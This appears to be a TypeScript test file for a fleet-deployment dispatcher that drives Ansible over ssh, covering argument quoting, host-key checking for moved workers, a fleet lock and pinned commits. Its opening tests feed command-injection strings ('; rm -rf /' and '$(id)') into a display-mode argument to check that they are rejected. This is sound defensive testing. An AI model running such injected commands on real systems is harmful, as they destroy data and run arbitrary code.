  // A value that never passed the refusal must not be able to emit anything at all, which is what keeps
  // the quoting claim true even if a caller ever reaches this function without the guard.
  assert.equal(displayModeExtraVars("1024x768'; rm -rf /"), "");
  assert.equal(displayModeExtraVars("$(id)x768"), "");
});

test("#1955: display.yml reads the very keys that -e writes, so the dict cannot drift from its consumer", () => {
  const play = readFileSync(
    fileURLToPath(new URL("../ansible/roles/worker/tasks/display.yml", import.meta.url)), "utf8");
  // The pin is cross-file on purpose: `displayModeExtraVars` names `worker_display_mode.width`/`.height`
  // by writing a dict with those keys, and nothing else would notice if the role renamed either one --
  // the flag would forward a var no task reads and every run would silently take the default again,
  // which is the exact failure this row exists to end.
  assert.match(play, /worker_display_mode\.width/);
  assert.match(play, /worker_display_mode\.height/);
  const emitted = displayModeExtraVars("800x600");
  for (const key of ["width", "height"]) {
    assert.ok(emitted.includes(`"${key}":`), `${key} must be in the forwarded dict: ${emitted}`);
    assert.match(play, new RegExp(`worker_display_mode\\.${key}`));
  }
});

/**
 * The text of the ONE `ssh(...)` call that builds ansible's argv, so an assertion about forwarding cannot
 * be satisfied by the same tokens appearing in a comment, an export or a test helper elsewhere in the file.
 *
 * A REGION AND NOT THE WHOLE FILE, and that is the entire reason this helper exists. `displayModeExtraVars`
 * is a pure exported function with its own tests, so every one of them passes while the dispatch never
 * calls it -- which is `--allow-edge-downgrade`'s original defect (#1955's own Region note: the obvious
 * spelling "silently did nothing") reproduced one level up. Measured while writing this: deleting
 * `+ displayModeExtraVars(displayMode)` from the argv builder left all seven other #1955 tests green.
 */
function argvBuilderSource() {
  const source = readFileSync(fileURLToPath(new URL("./fleet-playbook.ts", import.meta.url)), "utf8");
  const start = source.indexOf("systemd-run --unit=");
  const end = source.indexOf("/** What `--description` says of a run", start);
  assert.ok(start > 0 && end > start,
    "could not find the argv builder -- this helper's anchors have drifted from the code, and every "
    + "assertion using it would pass or fail for the wrong reason");
  return source.slice(start, end);
}

test("#1955: the argv builder CALLS displayModeExtraVars -- a forwarded flag nobody forwards is the defect", () => {
  const argv = argvBuilderSource();
  assert.match(argv, /\+ displayModeExtraVars\(displayMode\)/,
    "--display-mode is parsed, validated and refused correctly, and then not passed to ansible: the "
    + "operator is told the flag was accepted and the role still reads its default");
});

test("#1955 CONTROL: the argv region really is the argv, not an empty slice", () => {
  // Without this, `argvBuilderSource()` narrowing to nothing would make the assertion above unfalsifiable
  // in the passing direction -- and a region that matched nothing would be the quietest way to lose it.
  const argv = argvBuilderSource();
  // Shorter than this and the slice is not an argv builder: the real one is several hundred characters of
  // `-e` fragments, so a region that has collapsed to a line or two has lost its anchors.
  const SHORTEST_CREDIBLE_ARGV = 200;
  assert.ok(argv.length > SHORTEST_CREDIBLE_ARGV,
    `the argv region is ${argv.length} chars, which is not an argv builder`);
  // Two neighbours this row did not add, so the region is pinned by code that was already here.
  assert.match(argv, /\+ layerCommitsExtraVars\(layerCommits\)/);
  assert.match(argv, /\+ \(allowEdgeDowngrade \? " -e worker_edge_allow_downgrade=true" : ""\)/);
});

// --- #2832: what proves a moved worker's identity before a WRITE lands --------------------------------------
//
// The decisions are `fleet-host-identity.test.ts`'s; what is pinned HERE is that they are WIRED: the alias is
// read by name for a worker that did not move, a moved worker whose key does not match refuses the run and
// writes to nobody, and the strictness really is what ssh will apply.

/** The group var's `ansible_ssh_args`, folded to one line, and rendered for one worker the way Ansible's Jinja would. */
const renderedSshArgs = (name: string, strict?: string) => {
  const block = /^ansible_ssh_args: >-\n((?: {2}.+\n)+)/m.exec(GROUP_VARS)?.[1] ?? "";
  assert.ok(block, "group_vars/a11y_workers.yml sets ansible_ssh_args: ssh_args from ansible.cfg would otherwise win, first");
  return block.trim().split(/\s*\n\s*/).join(" ")
    .replace("{{ inventory_hostname }}", name).replaceAll("{{ inventory_hostname }}", name)
    .replace("{{ a11y_strict_host_key | default('accept-new') }}", strict ?? "accept-new");
};
const CFG_SSH_ARGS = /^ssh_args\s*=\s*(.+)$/m.exec(ANSIBLE_CFG)?.[1] ?? "";

/** ssh's own rule, which `man ssh_config` states: for each option the FIRST value obtained wins. */
const firstWins = (args: string) => {
  const effective = new Map<string, string>();
  for (const [, key, value] of args.matchAll(/-o\s+([A-Za-z]+)=(\S+)/g)) if (!effective.has(key.toLowerCase())) effective.set(key.toLowerCase(), value);
  return effective;
};

test("#2832: strictness added through common_args LOSES to ansible.cfg's accept-new; the group var's does not", () => {
  assert.match(CFG_SSH_ARGS, /StrictHostKeyChecking=accept-new/, "positive control: the config really does carry accept-new, first");
  const viaCommonArgs = firstWins(`${CFG_SSH_ARGS} -o HostKeyAlias=a11y-worker-3 -o StrictHostKeyChecking=yes`);
  assert.equal(viaCommonArgs.get("stricthostkeychecking"), "accept-new", "the trap: a check added AFTER ssh_args is silently not applied");
  assert.equal(firstWins(renderedSshArgs("a11y-worker-3", "yes")).get("stricthostkeychecking"), "yes", "the variable replaces ssh_args, so it is");
  assert.equal(firstWins(renderedSshArgs("a11y-worker-3")).get("stricthostkeychecking"), "accept-new", "and a worker that did not move is as it was");
});

const sshAvailable = spawnSync("ssh", ["-V"], { encoding: "utf8" }).status === 0;
test("#2832: the same first-wins reading holds in real ssh (`ssh -G`)", { skip: sshAvailable ? false : "no ssh binary on this machine; the pure reading above still runs" }, () => {
  // `-F /dev/null`: neither the account's ssh config nor the host's is read. In a sandbox with its own user namespace (atomaut's break-check) the host's files are not
  // owned by a user ssh knows, and it refuses to start on them (A11-1248).
  const effective = (args: string) => spawnSync("ssh", ["-F", "/dev/null", "-G", ...args.split(/\s+/), "192.0.2.99"], { encoding: "utf8" }).stdout;
  assert.match(effective(`${CFG_SSH_ARGS} -o StrictHostKeyChecking=yes`), /^stricthostkeychecking accept-new$/m);
  assert.match(effective(renderedSshArgs("a11y-worker-3", "yes")), /^stricthostkeychecking true$/m);
  assert.match(effective(renderedSshArgs("a11y-worker-3", "yes")), /^hostkeyalias a11y-worker-3$/m);
});

test("#2832 (6a): the control socket carries the worker's NAME, so B at A's address cannot ride A's multiplexed master", () => {
  const socket = (name: string) => firstWins(renderedSshArgs(name)).get("controlpath")?.replace("%h", "192.0.2.13").replace("%p", "22").replace("%r", "witness");
  assert.notEqual(socket("a11y-worker-3"), socket("a11y-worker-6"), "two workers at ONE address get two sockets");
  assert.match(String(socket("a11y-worker-3")), /a11y-worker-3/);
  const addressKeyed = firstWins(CFG_SSH_ARGS).get("controlpath")?.replace("%h", "192.0.2.13").replace("%p", "22").replace("%r", "witness");
  assert.equal(addressKeyed, "/tmp/a11y-cm-192.0.2.13-22-witness", "positive control: ansible.cfg's own path is keyed by address alone, which is the hole");
});

test("#2832: the group var restates ansible.cfg's multiplexing options, bar the three that differ on purpose", () => {
  const strip = (args: string) => [...firstWins(args)].filter(([key]) => !["stricthostkeychecking", "controlpath", "hostkeyalias"].includes(key))
    .map(([key, value]) => `${key}=${value}`).sort();
  const cfg = strip(CFG_SSH_ARGS);
  assert.ok(cfg.length >= 3, `positive control: ansible.cfg carries options to compare (${cfg.join(" ")})`);
  assert.deepEqual(strip(renderedSshArgs("a11y-worker-3")), cfg, "ControlMaster, ControlPersist and PreferredAuthentications must not drift between the two");
});

/** A control-plane double: answers each command by its shape, and records every command it was given. */
const controlPlane = ({ records, probes }: { records?: string; probes?: Record<string, string> }) => {
  const commands: string[] = [];
  const control = (command: string) => {
    commands.push(command);
    // The probe script contains `ssh-keygen -F` too (it asks whether a name has a record), so it is matched first.
    if (command.startsWith("export LC_ALL=C")) {
      return [...command.matchAll(/; probe (a11y-worker-\d+) ([0-9.]+)/g)].map(([, name, address]) => `${name}\t1\t${(probes ?? {})[address] ?? ""}`).join("\n");
    }
    return command.includes("ssh-keygen -F") ? records ?? "" : "";
  };
  return { control, commands };
};
const SSH_KEY = "AAAAC3NzaC1lZDI1NTE5AAAAIAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA";
const PINS = [3, 4, 6].map((n) => ({ name: `a11y-worker-${n}`, address: `192.0.2.1${n}` }));
const MOVED_3 = { name: "a11y-worker-3", movedTo: "192.0.2.99", pin: "192.0.2.13" };
const MOVED_6 = { name: "a11y-worker-6", movedTo: "192.0.2.96", pin: "192.0.2.16" };
const writeIdentity = (over: Partial<Parameters<typeof writeIdentityFor>[0]> & { control: (command: string) => string }) =>
  writeIdentityFor({ chosen: "deploy.yml", argv: [], limitFlag: undefined, moved: [], fleet: PINS,
    answering: new Set(PINS.map(({ name }) => name)), ...over });

test("#2832 FIXTURE 3: a worker silent at its pin and found by MAC whose recorded key does NOT match: the whole run is refused, nobody is aimed", () => {
  const { control, commands } = controlPlane({ probes: {
    "192.0.2.99": "Host key verification failed.",                        // w3's name has a recorded key; the box at .99 is not it
    "192.0.2.96": "witness@192.0.2.96: Permission denied (publickey)." } }); // w6 verified fine
  const result = writeIdentity({ control, moved: [MOVED_3, MOVED_6], answering: new Set(["a11y-worker-4"]) });
  assert.match(String(result.refusal), /a11y-worker-3: found at 192\.0\.2\.99, pinned 192\.0\.2\.13, NOT IDENTIFIED -- the key that answers is NOT the one recorded/);
  assert.deepEqual(result.addresses, {}, "w6 verified, and is STILL not aimed: a smaller-than-asked run is not what was asked for");
  assert.match(String(result.refusal), /Nothing was written\./);
  const probesRun = commands.filter((command) => command.startsWith("export LC_ALL=C"));
  assert.equal(probesRun.length, 1, "positive control: the probe really ran, so the refusal came from a verdict and not from silence");
  assert.match(probesRun[0], /PreferredAuthentications=none/, "and it offered no authentication, so it could not have written to anything");
  assert.ok(commands.every((command) => !/ansible|systemd-run|rm -f/.test(command)), `no step of this decision starts or stages anything: ${commands.join(" | ")}`);
});

test("#2832: the refusal is acted on BEFORE anything is staged or started, in main()", () => {
  const source = readFileSync(new URL("./fleet-playbook.ts", import.meta.url), "utf8")
    .replace(/\/\*[\s\S]*?\*\//g, "").replace(/^\s*\/\/.*$/gm, "");
  const mainBody = source.slice(source.indexOf("async function main() {"));
  // The order behind it (identity, then the checkout, then the unit) and the aim the unit gets are RUN in fleet-play-unit.test.ts.
  assert.match(mainBody, /const run: GatedRun = \{[^}]*\bmoved,[\s\S]*await runBehindTheGates\(run\);/, "a perfect gate that no run reaches refuses nothing");
  const enforce = source.slice(source.indexOf("async function enforceWriteIdentity"), source.indexOf("async function enforceWriteIdentity") + 2400);
  assert.match(enforce, /if \(result\.refusal\) \{\s*process\.stderr\.write\(`\$\{result\.refusal\}\\n`\);\s*process\.exit\(2\);/, "a refusal exits");
  assert.match(source, /\$\{override\.install\} \|\| exit 1;/, "a failed override write ends the command instead of starting the unit without it");
});

test("#2832 FIXTURE 4: the alias is read BY NAME for a worker that did NOT move, and seeding records the same name", () => {
  const { control, commands } = controlPlane({
    records: `=== a11y-worker-4 alias\n=== a11y-worker-4 pin\n192.0.2.14 ssh-ed25519 ${SSH_KEY}\n` });
  const result = writeIdentity({ control, fleet: [PINS[1]], answering: new Set(["a11y-worker-4"]) });
  assert.equal(result.refusal, null);
  assert.deepEqual(result.addresses, {}, "nothing moved: nobody is aimed anywhere but its pin");
  const append = commands.find((command) => command.includes(">>")) ?? "";
  const seededName = /'(a11y-worker-\d+) ssh-ed25519 /.exec(append)?.[1];
  assert.equal(seededName, "a11y-worker-4", `seeding wrote the worker's key under its NAME: ${append}`);
  const args = renderedSshArgs("a11y-worker-4");
  assert.equal(firstWins(args).get("hostkeyalias"), seededName, "the connection looks the key up under the SAME string it was recorded under");
  assert.equal(firstWins(args).get("stricthostkeychecking"), "accept-new", "and a worker that did not move keeps trust-on-first-use for a brand-new box");
  for (const n of [2, 3, 5, 9, 10]) assert.equal(firstWins(renderedSshArgs(`a11y-worker-${n}`)).get("hostkeyalias"), `a11y-worker-${n}`, "every worker, not a sample");
  assert.match(result.lines.join("\n"), /a11y-worker-4 by NAME/);
});

test("#2832: a healthy fleet adds NO override source and asks for no handshake; the unit is what it was", () => {
  const { control, commands } = controlPlane({});
  const result = writeIdentity({ control });
  assert.deepEqual([result.refusal, result.notice, result.addresses], [null, null, {}]);
  assert.equal(commands.filter((command) => command.startsWith("export LC_ALL=C")).length, 0, "no moved worker, no probe");
  const parts = overrideUnitParts({ unit: "a11y-fleet-deploy", aim: { addresses: {}, workers: ["a11y-worker-3"] }, ansibleCfgText: ANSIBLE_CFG });
  assert.deepEqual(parts, { install: "rm -f /run/a11y-fleet-deploy.addresses.yml", setenv: "" });
});

test("#2832: an identified moved worker is aimed through an inventory source of its own, appended LAST, never the inventory file", () => {
  const { control } = controlPlane({ probes: { "192.0.2.99": "witness@192.0.2.99: Permission denied (publickey)." } });
  const { addresses, notice } = writeIdentity({ control, moved: [MOVED_3], answering: new Set(["a11y-worker-4", "a11y-worker-6"]) });
  assert.deepEqual(addresses, { "a11y-worker-3": "192.0.2.99" });
  assert.match(String(notice), /aiming a11y-worker-3 at 192\.0\.2\.99/);
  const { install, setenv } = overrideUnitParts({ unit: "a11y-fleet-deploy", aim: { addresses, workers: PINS.map(({ name }) => name) }, ansibleCfgText: ANSIBLE_CFG });
  const sources = inventorySources(ANSIBLE_CFG);
  assert.equal(setenv, ` --setenv=ANSIBLE_INVENTORY=${[...sources, "/run/a11y-fleet-deploy.addresses.yml"].join(",")}`,
    "the config's own sources, restated in its own order, then the override");
  assert.match(install, /^rm -f \/run\/a11y-fleet-deploy\.addresses\.yml && printf %s [A-Za-z0-9+/=]+ \| base64 -d > \/run\/a11y-fleet-deploy\.addresses\.yml$/);
  assert.ok(!sources.includes("/run/a11y-fleet-deploy.addresses.yml") && !install.includes("inventory.yml >"), "the inventory file is not what is written");
});

test("#2832: only a moved worker THIS RUN touches can refuse it, and --allow-offline names a moved worker", () => {
  assert.deepEqual([undefined, "a11y_workers", "a11y-worker-3", "a11y-worker-4,a11y-worker-3", "a11y-worker-4"].map((limit) => limitTouches("a11y-worker-3", limit)),
    [true, true, true, true, false]);
  const refusing = controlPlane({ probes: { "192.0.2.99": "Host key verification failed." } });
  assert.equal(writeIdentity({ control: refusing.control, moved: [MOVED_3], limitFlag: "a11y-worker-4" }).refusal, null,
    "a --limit that never touches the moved worker is not refused over it");
  assert.equal(refusing.commands.filter((command) => command.startsWith("export LC_ALL=C")).length, 0, "and it is not even probed");
  assert.ok(writeIdentity({ control: controlPlane({ probes: { "192.0.2.99": "Host key verification failed." } }).control, moved: [MOVED_3], limitFlag: "a11y-worker-3" }).refusal,
    "positive control: the SAME moved worker, in the limit, is refused");
  const named = writeIdentity({ control: refusing.control, moved: [MOVED_3], argv: ["--allow-offline=a11y-worker-3"] });
  assert.equal(named.refusal, null);
  assert.deepEqual(named.addresses, {});
  const gate = { hold: false, off: [] as string[], unknown: [] as string[], moved: [{ name: "a11y-worker-3", movedTo: "192.0.2.99" }] };
  assert.deepEqual(linkGate({ chosen: "deploy.yml", gate, allowOffline: ["a11y-worker-3"] }), { refusal: null, notice: null });
  assert.match(String(linkGate({ chosen: "deploy.yml", gate, allowOffline: ["a11y-worker-9"] }).refusal), /never held.*Moved by MAC, and so nameable: a11y-worker-3/);
  assert.match(String(linkGate({ chosen: "deploy.yml", gate: { hold: false, off: [], unknown: [] }, allowOffline: ["a11y-worker-3"] }).refusal), /no box is held/,
    "and a name for a worker that is neither held nor moved is still refused");
});

test("#2832 (6b): the alias covers EVERY playbook that targets workers, and the two it skips target the control plane", async () => {
  const targetsWorkers = (playbook: string) =>
    [...readFileSync(new URL(`../ansible/${playbook}`, import.meta.url), "utf8").matchAll(/^\s*-?\s*hosts:\s*(.+)$/gm)].some(([, hosts]) => hosts.includes("a11y_workers"));
  const touching = PLAYBOOKS.filter(targetsWorkers);
  const skipped = PLAYBOOKS.filter((playbook) => !targetsWorkers(playbook));
  assert.ok(touching.length >= 5 && touching.includes("deploy.yml") && touching.includes("recover.yml"), `positive control: ${touching.join(", ")}`);
  assert.deepEqual(skipped.sort(), ["control-host-install.yml", "inventory-install.yml"]);
  for (const playbook of skipped) {
    const { control, commands } = controlPlane({});
    assert.equal(writeIdentity({ chosen: playbook, control }).refusal, null);
    assert.equal(commands.length, 0, `${playbook} writes to no worker, so it asks the control plane nothing`);
  }
  for (const playbook of touching) {
    const { control, commands } = controlPlane({});
    writeIdentity({ chosen: playbook, control });
    assert.ok(commands.length > 0, `${playbook} targets workers, so its keys are seeded by name`);
  }
  assert.match(GROUP_VARS, /^ansible_ssh_args:/m, "the alias is a connection-level group var, so every playbook above gets it without opting in");
});

test("#2832: an unreadable keys file REFUSES deploy and provision (which already refuse without an inventory) and only WARNS a repair path", () => {
  for (const chosen of ["deploy.yml", "provision-role.yml", "patch.yml"]) {
    const failure = identityStepFailure({ chosen, message: "ssh to the control plane failed" });
    assert.equal(failure.refuse, true, chosen);
    assert.match(failure.message, /Could not ask is not may proceed/);
  }
  const repair = PLAYBOOKS.filter((chosen) => !["deploy.yml", "provision-role.yml", "patch.yml"].includes(chosen));
  assert.ok(repair.includes("recover.yml") && repair.length >= 5, "positive control: the repair paths are in the population");
  for (const chosen of repair) {
    const failure = identityStepFailure({ chosen, message: "ssh to the control plane failed" });
    assert.equal(failure.refuse, false, `${chosen} must still run when the keys cannot be read: recover.yml exists for a box that is wedged`);
    assert.match(failure.message, /^WARNING /);
  }
});

// ---------------------------------------------------------------------------------------------------------
// a11ign#5014 -- the fleet lock: which plays take it, with what longest run, and where the unit's end hooks in.
// ---------------------------------------------------------------------------------------------------------

type TakeCall = Parameters<typeof import("./fleet-lock.ts").takeFleetLock>[0];
const lockOf = (operation: string, expiresAt: number) => ({ operation, holder: "agents:1", takenAt: 0, expiresAt });
const NOW = 1_760_000_000_000;

test("#5014 the lock is taken for deploy.yml, provision-role.yml and patch.yml and for no other play (sleep.yml among them)", () => {
  const taking: string[] = [];
  const notTaking: string[] = [];
  for (const chosen of PLAYBOOKS) {
    let called: TakeCall | null = null;
    const step = lockTakeStep({ chosen, followBudgetMs: 1234, now: NOW, take: ((call: TakeCall) => {
      called = call;
      return { taken: true, replacedUnreadable: false, lock: lockOf(call.operation, call.now + call.longestRunMs) };
    }) as never });
    (called ? taking : notTaking).push(chosen);
    if (called) {
      assert.deepEqual({ operation: (called as TakeCall).operation, longestRunMs: (called as TakeCall).longestRunMs, now: (called as TakeCall).now },
        { operation: chosen, longestRunMs: 1234, now: NOW }, "the operation is the play, and its longest run is the budget this command watches it for");
      assert.match(step.notice ?? "", /fleet lock taken for /);
    } else {
      assert.deepEqual(step, { refusal: null, notice: null }, `${chosen}: no lock, no notice`);
    }
  }
  assert.deepEqual(taking.sort(), ["deploy.yml", "own-nvda.yml", "patch.yml", "provision-role.yml", "recover.yml"], "positive control: these take it");
  assert.ok(notTaking.includes("sleep.yml") && notTaking.includes("freeze.yml"), "negative control: sleep.yml (auto-off's own dispatch) and freeze.yml do not");
  assert.deepEqual([...FLEET_LOCK_PLAYBOOKS].sort(), taking.sort(), "the list names only plays the launcher can start, so no entry is vacuous");
});

test("#5014 a different operation's fresh lock REFUSES the start, in words naming it; no take means no refusal", () => {
  const held = lockOf("provision-role.yml", NOW + 3_600_000);
  const step = lockTakeStep({ chosen: "deploy.yml", followBudgetMs: 1_800_000, now: NOW, take: (() => ({ taken: false, held })) as never });
  assert.match(step.refusal ?? "", /^REFUSING deploy\.yml: the fleet lock is held by provision-role\.yml/);
  assert.equal(step.notice, null);
  const sleep = lockTakeStep({ chosen: "sleep.yml", followBudgetMs: 1, now: NOW, take: (() => ({ taken: false, held })) as never });
  assert.equal(sleep.refusal, null, "negative control: a play that takes no lock is never refused by one");
});

test("#5014 the unit's end shortens the lock by its own operation, for the lock plays only, and a control plane that cannot be asked is said and not thrown", () => {
  const ended: string[] = [];
  const end = ((call: { operation: string; now: number }) => { ended.push(`${call.operation}@${call.now}`); return { ended: true, lock: lockOf(call.operation, 0) }; }) as never;
  for (const chosen of PLAYBOOKS) lockEndStep({ chosen, now: NOW, end });
  assert.deepEqual(ended.sort(), ["deploy.yml", "own-nvda.yml", "patch.yml", "provision-role.yml", "recover.yml"].map((name) => `${name}@${NOW}`));
  const failed = lockEndStep({ chosen: "patch.yml", now: NOW, end: (() => { throw new Error("ssh: no route to host"); }) as never });
  assert.equal(failed.failed, true);
  assert.match(failed.notice ?? "", /NOT shortened \(ssh: no route to host\).*expires on its own/s);
  assert.match(lockEndStep({ chosen: "patch.yml", now: NOW, end: (() => ({ ended: true, lock: lockOf("patch.yml", 0) })) as never }).notice ?? "",
    new RegExp(`${LOCK_GRACE_MINUTES} min`));
});

test("#5014 the wiring: the claim is taken before the unit starts, from the budget this command watches, and shortened after the follow on every exit", () => {
  const source = readFileSync(new URL("./fleet-playbook.ts", import.meta.url), "utf8")
    .replace(/\/\*[\s\S]*?\*\//g, "").replace(/^\s*\/\/.*$/gm, "");
  const gated = source.slice(source.indexOf("function runBehindTheGates("));
  assert.ok(gated.indexOf("await holdRun(") > 0 && gated.indexOf("await holdRun(") < gated.indexOf("await startRun("), "taken before the unit's start exists");
  assert.match(readFileSync(new URL("./fleet-deploy-runs/hold.ts", import.meta.url), "utf8"), /function refuseBlocked[\s\S]*?return exit\(2\)/, "a refusal exits 2, as every other gate here does");
  // The claim's end after the follow, on each ending, is RUN in fleet-play-unit.test.ts.
  assert.match(source, /followBudgetMs: patchGate\.followBudgetMs, trial:/, "main hands on the SAME budget the gate set: no run length is copied");
  const start = source.slice(source.indexOf("function startPlaybookUnit("));
  assert.match(start.slice(0, start.indexOf("return unit;")), /exitUnitFailedToStart\(\{ chosen, boxes, cause, booked \}, deps\);/);
  assert.match(source, /function exitUnitFailedToStart[\s\S]*?endLock = endFleetLock[\s\S]*?FAILED TO START[\s\S]*?endLock\(chosen\);\s*return exit\(failure\.status/,
    "a unit that never started holds nobody awake");
});

// ---------------------------------------------------------------------------------------------------------
// a11ign#5030 -- a `wake` lock is a KEEP, not a claim: the three lock plays take it over.
// ---------------------------------------------------------------------------------------------------------

/** The control plane's `runs/fleet-lock.json` as a directory of this machine's, under the REAL `flock` and `node`. */
function lockPlane() {
  const root = mkdtempSync(join(tmpdir(), "fleet-lock-"));
  const transport = (command: string) =>
    execFileSync("sh", ["-c", command.replaceAll(CONTROL_PLANE_CHECKOUT_PATH, root)], { encoding: "utf8" });
  const file = FLEET_LOCK_PATH.replace(CONTROL_PLANE_CHECKOUT_PATH, root);
  const calls = { end: [] as { operation: string; holder?: string }[], take: 0 };
  return {
    file, calls, transport,
    held: () => (existsSync(file) ? JSON.parse(readFileSync(file, "utf8")) : null),
    seed: (operation: string, holder: string, { at = NOW, endedAt }: { at?: number; endedAt?: boolean } = {}) => {
      takeFleetLock({ operation, holder, longestRunMs: LOCK_GRACE_MS, now: at, transport });
      if (endedAt) expireFleetLock({ operation, holder, now: at, transport });
    },
    take: ((call: Parameters<typeof takeFleetLock>[0]) => {
      calls.take += 1;
      return takeFleetLock({ ...call, holder: "agents:9", transport });
    }) as typeof takeFleetLock,
    end: ((call: Parameters<typeof expireFleetLock>[0]) => {
      calls.end.push({ operation: call.operation, holder: call.holder });
      return expireFleetLock({ ...call, transport });
    }) as typeof expireFleetLock,
    dispose: () => rmSync(root, { recursive: true, force: true }),
  };
}

test("#5030 2: deploy.yml, provision-role.yml and patch.yml each TAKE OVER a fresh `wake` lock instead of refusing", () => {
  for (const chosen of FLEET_LOCK_PLAYBOOKS) {
    const plane = lockPlane();
    try {
      plane.seed("wake", "laptop:7");
      const control = takeFleetLock({ operation: chosen, longestRunMs: 1000, now: NOW, holder: "agents:9", transport: plane.transport });
      assert.equal(control.taken, false, `${chosen}: the control: the bare take DOES refuse a fresh wake lock, so the take-over below is the step's doing`);
      const step = lockTakeStep({ chosen, followBudgetMs: 1000, now: NOW, take: plane.take, end: plane.end });
      assert.equal(step.refusal, null, chosen);
      assert.match(step.notice ?? "", new RegExp(`fleet lock taken for ${chosen.replace(".", "\\.")} \\(it took over the lock fleet:wake held`));
      const own = { operation: chosen, holder: "agents:9", takenAt: NOW, expiresAt: NOW + 1000 };
      assert.deepEqual(plane.held(), { ...own, claims: [own] },
        `${chosen}: the lock on disk is now its own, not the wake's`);
      assert.deepEqual(plane.calls.end, [{ operation: "wake", holder: "laptop:7" }], "ended by the wake's own holder, and only that");
    } finally { plane.dispose(); }
  }
});

test("#5030 2: a fresh `provision-role.yml` lock still REFUSES patch.yml and deploy.yml, and nothing is ended", () => {
  const plane = lockPlane();
  try {
    plane.seed("provision-role.yml", "agents:1");
    const before = plane.held();
    for (const chosen of ["patch.yml", "deploy.yml"]) {
      const step = lockTakeStep({ chosen, followBudgetMs: 1000, now: NOW + 1, take: plane.take, end: plane.end });
      assert.match(step.refusal ?? "", new RegExp(`^REFUSING ${chosen.replace(".", "\\.")}: the fleet lock is held by provision-role\\.yml`));
    }
    assert.deepEqual(plane.held(), before, "the lock is untouched");
    assert.deepEqual(plane.calls.end, [], "a lock that is not a wake's is never ended on its behalf");
    // the positive control: the same lock, once its operation has ended, refuses nobody (fleet-lock.ts) and nothing is taken over
    const endedPlane = lockPlane();
    try {
      endedPlane.seed("provision-role.yml", "agents:1", { endedAt: true });
      assert.equal(lockTakeStep({ chosen: "patch.yml", followBudgetMs: 1000, now: NOW + 1, take: endedPlane.take, end: endedPlane.end }).refusal, null);
      assert.deepEqual(endedPlane.calls.end, []);
    } finally { endedPlane.dispose(); }
  } finally { plane.dispose(); }
});

test("#5030 2: an EXPIRED wake lock is just taken: nothing is ended, and the notice does not claim a take-over", () => {
  const plane = lockPlane();
  try {
    plane.seed("wake", "laptop:7", { at: NOW - LOCK_GRACE_MS - 1 });
    const step = lockTakeStep({ chosen: "provision-role.yml", followBudgetMs: 1000, now: NOW, take: plane.take, end: plane.end });
    assert.equal(step.refusal, null);
    assert.doesNotMatch(step.notice ?? "", /took over/);
    assert.deepEqual(plane.calls.end, []);
    assert.equal(plane.held().operation, "provision-role.yml");
  } finally { plane.dispose(); }
});

test("#5030 2: the take-over is BOUNDED: a wake lock that is somehow always fresh is a refusal after two passes, not a loop", () => {
  const held = { operation: "wake", holder: "laptop:7", takenAt: NOW, expiresAt: NOW + LOCK_GRACE_MS };
  const ended: unknown[] = [];
  let takes = 0;
  const step = lockTakeStep({ chosen: "patch.yml", followBudgetMs: 1000, now: NOW,
    take: (() => { takes += 1; return { taken: false, held }; }) as never,
    end: ((call: unknown) => { ended.push(call); return { ended: false }; }) as never });
  assert.match(step.refusal ?? "", /^REFUSING patch\.yml: the fleet lock is held by wake/);
  assert.equal(ended.length, 2);
  assert.equal(takes, 3, "one take, then one after each end");
});

// ---------------------------------------------------------------------------------------------------------
// #5512: `fleet:provision` asked every guest to fast-forward to a CONTROL commit, which a guest (a clone of the core)
// does not hold, and nothing asserted the guest landed on anything.

// #5515: the core commit both core plays are handed is the one deploy-pins.json DECLARES, not control's own `rev-parse`.
test("#5512/#5515/A11-948: a guest is handed the declared core commit, and no control commit or branch name", () => {
  const core = "7e751f5682c1ad35280e24ca424bab3023fc3a40";
  assert.equal(guestCommitVars({ core }), ` -e a11y_expected_commit=${core}`);
  const source = readFileSync(new URL("./fleet-playbook.ts", import.meta.url), "utf8").replace(/^\s*\/\/.*$/gm, "");
  assert.equal(source.split("-e a11y_expected_commit=").length - 1, 1,
    "the dispatcher builds it in ONE place (guestCommitVars), so no play can bypass the rule");
  // `main` carries no core value onward: the one that reaches the guests is read where it is used. (The ORDER of the pin's
  // refusal and the first write is run, not read, in the `moveControlPlane` test below.)
  const main = source.slice(source.indexOf("async function main() {"));
  assert.doesNotMatch(main, /\bcore\b/, "main carries no core value onward");
});

test("#5515: a missing core pin refuses BEFORE the control plane is written to (observed by running moveControlPlane)", () => {
  const asked: string[] = [];
  const ssh = (command: string) => { asked.push(command); return ""; };
  const refusal = new Error("deploy-pins.json declares no core commit");
  assert.throws(() => moveControlPlane({ ref: "HEAD", expected: "a".repeat(40), layerCommits: {} },
    { ssh, declaredCore: () => { throw refusal; } }), refusal);
  assert.deepEqual(asked, [], "the control plane was not asked for anything");
  // The positive control: with a pin the same call DOES write, once, so the empty list above is the refusal and not a no-op.
  const order: string[] = [];
  moveControlPlane({ ref: "HEAD", expected: "a".repeat(40), layerCommits: {} },
    { ssh: (command, options) => { order.push("ssh"); if (command.includes("checkout-step.lock")) return JSON.stringify({ action: "moved", head: "a".repeat(40) });
      return options?.capture ? "nvda-worker 0.13.1 0.13.1\nscreenreader-fleet 0.11.0 0.11.0\n" : command; },
      declaredCore: () => { order.push("pin"); return "7".repeat(40); },
      refuse: () => { throw new Error("the plane's installed layers read as lagging"); } });
  assert.deepEqual(order, ["pin", "ssh", "ssh"], "the pin is read, the plane's layers are read, then the control plane is written to");
});

/** Runs `startPlaybookUnit` for real with the three outside reaches replaced, and returns what it asked of each, in order. */
function startUnitObserved({ chosen, pin, apply = false }: { chosen: string; pin: string; apply?: boolean }) {
  const calls: string[] = [];
  const unit = startPlaybookUnit({ chosen, limitFlag: undefined, serialFlag: undefined, allowEdgeDowngrade: false,
    apply, displayMode: undefined, layerCommits: {}, aim: { addresses: {}, workers: [] }, startedAt: "2026-12-28T00:00:00.000Z" },
  { ssh: (command) => { calls.push(`ssh ${command}`); return ""; },
    declaredCore: () => { calls.push("pin"); return pin; } });
  return { unit, calls, command: calls.find((call) => call.startsWith("ssh ")) ?? "" };
}

test("#5515: the command the dispatcher sends carries the DECLARED core commit for every core play, observed by running it", () => {
  const pin = "7e751f5682c1ad35280e24ca424bab3023fc3a40";
  for (const chosen of ["deploy.yml", "provision-role.yml"]) {
    const { command, calls, unit } = startUnitObserved({ chosen, pin });
    assert.match(command, new RegExp(`ansible-playbook ${chosen.replace(".", "\\.")} .*-e a11y_expected_commit=${pin}( |$)`), `${chosen} is handed the pin`);
    assert.equal(command.split("-e a11y_expected_commit=").length - 1, 1, "once, so no second value can win");
